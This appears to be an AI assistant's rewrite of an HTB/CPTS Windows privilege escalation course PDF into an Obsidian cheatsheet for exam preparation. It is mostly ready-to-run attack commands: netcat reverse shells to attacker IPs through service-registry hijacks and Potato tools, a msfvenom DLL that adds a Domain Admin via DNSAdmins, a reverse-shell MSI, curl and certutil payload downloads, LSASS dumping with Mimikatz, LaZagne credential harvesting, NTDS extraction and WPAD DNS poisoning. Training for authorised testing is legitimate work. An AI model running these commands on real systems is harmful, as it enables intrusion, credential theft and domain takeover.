Here is the **"Best of Both Worlds"** version of the **HTB/CPTS Windows Privilege Escalation Cheatsheet** you uploaded. 

I have taken every single command, edge-case technique, and lab-specific payload from the PDF (including the DNS Admin DLL hijack, the Capcom driver exploit, the `srrstr.dll` UAC bypass, and the WPAD DNS poisoning) and structured them into a clean, highly actionable Obsidian format.

---

```markdown
tags:
  - cpts
  - penetration-testing
  - windows-privilege-escalation
  - cheatsheet
  - active-directory
  - post-exploitation
date: "2026-09-23"
status: complete
difficulty: advanced

# Windows Privilege Escalation (CPTS Master Cheatsheet)

> [!ABSTRACT] Goal
> Elevate privileges from a standard user to Local Administrator or `NT AUTHORITY\SYSTEM` by exploiting misconfigurations, vulnerable services, token privileges, and Active Directory integration points.

> [!CAUTION] Rule
> **⚠️ Always verify your environment.** Some exploits (like Potato attacks or DLL hijacking) are highly dependent on the Windows OS version and installed patches. Always run `systeminfo` and check UAC/Defender status first.

---

## 📋 Phase 1: Initial Enumeration & Situational Awareness

### Network, System & Security Controls
```powershell
# Network & Routing
ipconfig /all
arp -a
route print
netstat -ano

# System & Patch Information
systeminfo
wmic qfe                                      # Installed patches/updates
wmic product get name                         # Installed programs
[environment]::OSVersion.Version              # Exact Windows version

# Security Controls (Defender & AppLocker)
Get-MpComputerStatus                          # Windows Defender status
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections
Get-AppLockerPolicy -Local | Test-AppLockerPolicy -path C:\Windows\System32\cmd.exe -User Everyone

# UAC Status
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v EnableLUA
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v ConsentPromptBehaviorAdmin
```

### Users, Groups, Processes & Pipes
```powershell
# Identity & Permissions
echo %USERNAME%
whoami /priv                                  # Crucial: Check for SeImpersonate, SeDebug, SeLoadDriver
whoami /groups
net user
net localgroup administrators
net accounts                                  # Password policy
query user                                    # Currently logged-in users

# Processes & Named Pipes
tasklist /svc
pipelist.exe /accepteula                      # List named pipes
gci \\.\pipe\                                 # PowerShell pipe listing
accesschk.exe /accepteula \\.\Pipe\lsass -v   # Check pipe permissions
```

---

## 🔑 Phase 2: Credential Hunting & Theft

### File System & History Searching
```powershell
# Search files for passwords
findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml
findstr /spin "password" *.*
select-string -Path C:\Users\htb-student\Documents\*.txt -Pattern password

# Search for sensitive file extensions
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ *.config
Get-ChildItem C:\ -Recurse -Include *.rdp, *.config, *.vnc, *.cred -ErrorAction Ignore

# PowerShell History & Saved Credentials
(Get-PSReadLineOption).HistorySavePath
gc (Get-PSReadLineOption).HistorySavePath
$credential = Import-Clixml -Path 'C:\scripts\pass.xml'   # Decrypt exported PS credentials
cmdkey /list                                              # Windows Credential Manager

# Chrome Dictionary & Wireless Passwords
gc 'C:\Users\htb-student\AppData\Local\Google\Chrome\User Data\Default\Custom Dictionary.txt' | Select-String password
netsh wlan show profile
netsh wlan show profile ilfreight_corp key=clear
```

### Automated Dumping Tools
```powershell
# LSASS Dumping (ProcDump + Mimikatz)
procdump.exe -accepteula -ma lsass.exe lsass.dmp
# In Mimikatz: sekurlsa::minidump lsass.dmp
# In Mimikatz: sekurlsa::logonpasswords

# Comprehensive Credential Harvesting
.\SharpChrome.exe logins /unprotect           # Chrome saved passwords
.\lazagne.exe all                             # All LaZagne modules (browsers, sysadmin, etc.)
Invoke-SessionGopher -Target WINLPE-SRV01     # PuTTY/WinSCP/RDP saved sessions
```

---

## 💥 Phase 3: Exploitation Vectors

### ⚙️ 1. Service Misconfigurations & Registry
```powershell
# Writable Service Binaries
icacls "C:\Program Files (x86)\PCProtect\SecurityService.exe"
cmd /c copy /Y SecurityService.exe "C:\Program Files (x86)\PCProtect\SecurityService.exe"

# Unquoted Service Paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """

# Weak Registry ACLs (ImagePath Hijack)
accesschk.exe /accepteula "mrb3n" -kvuqsw hklm\System\CurrentControlSet\services
Set-ItemProperty -Path HKLM:\SYSTEM\CurrentControlSet\Services\ModelManagerService -Name "ImagePath" -Value "C:\Users\john\Downloads\nc.exe -e cmd.exe 10.10.10.205 443"

# Startup Programs
Get-CimInstance Win32_StartupCommand | select Name, command, Location, User | fl
```

### 🎫 2. Token Privileges (Potato Attacks)
```powershell
# JuicyPotato (Windows < Server 2019)
c:\tools\JuicyPotato.exe -l 53375 -p c:\windows\system32\cmd.exe -a "/c c:\tools\nc.exe 10.10.14.3 443 -e cmd.exe" -t *

# PrintSpoofer (Windows 10 / Server 2016/2019/2022)
c:\tools\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.14.3 8443 -e cmd"
```

### 🗄️ 3. MSSQL `xp_cmdshell`
```bash
# Connect via Impacket
mssqlclient.py sql_dev@10.129.43.30 -windows-auth
```
```sql
-- Inside MSSQL shell
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami
```

### 🌐 4. DNS Admins / DLL Hijacking (Domain Escalation)
> [!WARNING] High Value AD Vector
> If you are in the `DNSAdmins` group, you can load a malicious DLL into the DNS service (which runs as SYSTEM on the Domain Controller).
```bash
# 1. Generate malicious DLL (e.g., adds user to Domain Admins)
msfvenom -p windows/x64/exec cmd='net group "domain admins" netadm /add /domain' -f dll -o adduser.dll

# 2. Load DLL into DNS Service (from target or via RPC)
dnscmd.exe /config /serverlevelplugindll adduser.dll

# 3. Restart DNS Service to trigger
sc stop dns
sc start dns

# 4. Cleanup (Crucial!)
reg delete \\10.129.43.9\HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters /v ServerLevelPluginDll
```

### 🛡️ 5. UAC Bypass (`srrstr.dll` / SystemPropertiesAdvanced)
```powershell
# 1. Download malicious srrstr.dll to WindowsApps folder
curl http://10.10.14.3:8080/srrstr.dll -O "C:\Users\sarah\AppData\Local\Microsoft\WindowsApps\srrstr.dll"

# 2. Trigger the UAC bypass (executes DLL as High Integrity)
rundll32 shell32.dll,Control_RunDLL C:\Users\sarah\AppData\Local\Microsoft\WindowsApps\srrstr.dll
```

### 📦 6. AlwaysInstallElevated (MSI)
```powershell
# Check if enabled (Both MUST be 1)
reg query HKEY_CURRENT_USER\Software\Policies\Microsoft\Windows\Installer
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer

# Generate and execute malicious MSI
msfvenom -p windows/shell_reverse_tcp lhost=10.10.14.3 lport=9443 -f msi > aie.msi
msiexec /i c:\users\htb-student\desktop\aie.msi /quiet /qn /norestart
```

### 🚗 7. SeLoadDriverPrivilege (Capcom.sys)
```powershell
# 1. Compile EnableSeLoadDriverPrivilege.cpp
cl /DUNICODE /D_UNICODE EnableSeLoadDriverPrivilege.cpp

# 2. Register the vulnerable Capcom driver in registry
reg add HKCU\System\CurrentControlSet\CAPCOM /v ImagePath /t REG_SZ /d "\??\C:\Tools\Capcom.sys"
reg add HKCU\System\CurrentControlSet\CAPCOM /v Type /t REG_DWORD /d 1

# 3. Load the driver
EoPLoadDriver.exe System\CurrentControlSet\Capcom c:\Tools\Capcom.sys

# 4. Verify it loaded
.\DriverView.exe /stext drivers.txt
cat drivers.txt | Select-String -pattern Capcom
# (Once loaded, use tools like Dumpcap or Mimikatz to exploit the driver for SYSTEM)
```

---

## 🧠 Phase 4: Post-Exploitation, AD & Cleanup

### Active Directory & NTDS Extraction
```powershell
# Extracting NTDS.dit (if you have SYSTEM/Backup rights)
robocopy /B E:\Windows\NTDS\ntds ntds.dit
secretsdump.py -ntds ntds.dit -system SYSTEM -hashes lmhash:nthash LOCAL

# WPAD DNS Poisoning (If Global Query Block List is disabled)
Set-DnsServerGlobalQueryBlockList -Enable $false -ComputerName dc01.inlanefreight.local
Add-DnsServerResourceRecordA -Name wpad -ZoneName inlanefreight.local -ComputerName dc01.inlanefreight.local -IPv4Address 10.10.14.3
```

### File Ownership & Event Log Hunting
```powershell
# Taking ownership of restricted files
dir /q C:\backups\wwwroot\web.config
takeown /f C:\backups\wwwroot\web.config
icacls "C:\backups\wwwroot\web.config" /grant htb-student:F

# Hunting Event Logs for executed commands (Event ID 4688)
wevtutil qe Security /rd:true /f:text | Select-String "/user"
Get-WinEvent -LogName security | where {$_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'} | Select-Object @{name='CommandLine';expression={$_.Properties[8].Value}}
```

### Automated Tools & File Transfers
```powershell
# File Transfers
certutil.exe -urlcache -split -f http://10.10.14.3:8080/shell.bat shell.bat
certutil -encode file1 encodedfile
certutil -decode encodedfile file2

# Automated Enumeration
.\SharpUp.exe audit
.\accesschk64.exe /accepteula -s -d C:\Scripts\
python2.7 windows-exploit-suggester.py --update
python2.7 windows-exploit-suggester.py --database 2021-05-13-mssb.xls --systeminfo win7lpe-systeminfo.txt

# Mounting Virtual Disks on Linux Attack Box
guestmount -a SQL01-disk1.vmdk -i --ro /mnt/vmd
guestmount --add WEBSRV10.vhdx --ro /mnt/vhdx/ -m /dev/sda1
```

---

## 🗺️ Exam Mental Model

```text
Windows PrivEsc Triage Flow
 ├── Enum ➔ whoami /priv ➔ systeminfo ➔ AppLocker/Defender ➔ Pipes
 ├── Hunt ➔ PS History ➔ findstr "password" ➔ cmdkey /list ➔ LaZagne
 ├── Services ➔ Unquoted Paths ➔ Writable Binaries ➔ Registry ImagePath
 ├── Tokens ➔ SeImpersonate (PrintSpoofer) ➔ SeLoadDriver (Capcom)
 ├── AD/Domain ➔ MSSQL xp_cmdshell ➔ DNSAdmins DLL ➔ LAPS/NTDS
 └── Bypasses ➔ UAC (srrstr.dll) ➔ AlwaysInstallElevated (MSI)
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (EDR/Logs) | Mitigation |
|---|---|---|
| **DNSAdmin DLL Hijack** | Event ID 770 (DNS Server plugin DLL loaded), unexpected `sc stop/start dns`. | Restrict `DNSAdmins` group membership. Monitor registry key `ServerLevelPluginDll`. |
| **LSASS Dumping** | Event ID 4663 (Handle requested on LSASS), EDR alerts on `procdump` or `mimikatz`. | Enable Credential Guard, restrict `SeDebugPrivilege`, use EDR to block LSASS access. |
| **UAC Bypasses** | Registry modifications in `HKCU\Software\Classes` or `AppData\Local\Microsoft\WindowsApps`. | Set UAC to "Always Notify", monitor for suspicious DLL loads via `rundll32`. |
| **AlwaysInstallElevated** | Event ID 4672 (Admin privileges assigned to MSI), unexpected `msiexec` executions. | Never enable `AlwaysInstallElevated` in Group Policy. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **`whoami /priv` dictates your path:** If you see `SeImpersonatePrivilege`, immediately reach for `PrintSpoofer` or `GodPotato`. If you see `SeLoadDriverPrivilege`, look for `Capcom.sys`.
> 2. **DNSAdmins = Domain Admin:** If you compromise a user in the `DNSAdmins` group, you don't need Kerberoasting or DCSync. Just load a malicious DLL into the DNS service on the DC and restart it.
> 3. **AppLocker is the final boss:** If AppLocker is enabled, standard `cmd.exe` and `powershell.exe` might be blocked. You will need to find writable directories outside of `C:\Windows` and `C:\Program Files` to execute your tools, or use LOLBINs (Living Off the Land Binaries).
> 4. **Always clean up DNS and Services:** If you hijack the DNS service or change a service `binpath`, the system will become unstable or alert the SOC if you don't revert the registry keys and restart the service normally.

---

## 🔗 Related Topics
- [[Active Directory Enumeration]]
- [[Pass the Hash / Pass the Ticket]]
- [[Pivoting and Tunneling]]
- [[Linux Privilege Escalation]]

---

## 🧪 Practice
- [ ] Exploit the `DNSAdmins` group by generating a malicious DLL with `msfvenom`, loading it via `dnscmd`, and restarting the DNS service to add a user to Domain Admins.
- [ ] Bypass UAC using the `srrstr.dll` hijack technique and verify your integrity level changed to "High".
- [ ] Use `Procdump` to dump LSASS, transfer the `.dmp` file to your attack box, and extract hashes with `pypykatz` or `mimikatz`.
- [ ] Identify an Unquoted Service Path, verify your write permissions with `accesschk`, and place a malicious executable to gain SYSTEM.
- [ ] Mount a stolen `.vmdk` or `.vhdx` file on your Linux attack box using `guestmount` to extract the SAM and SYSTEM hives.
```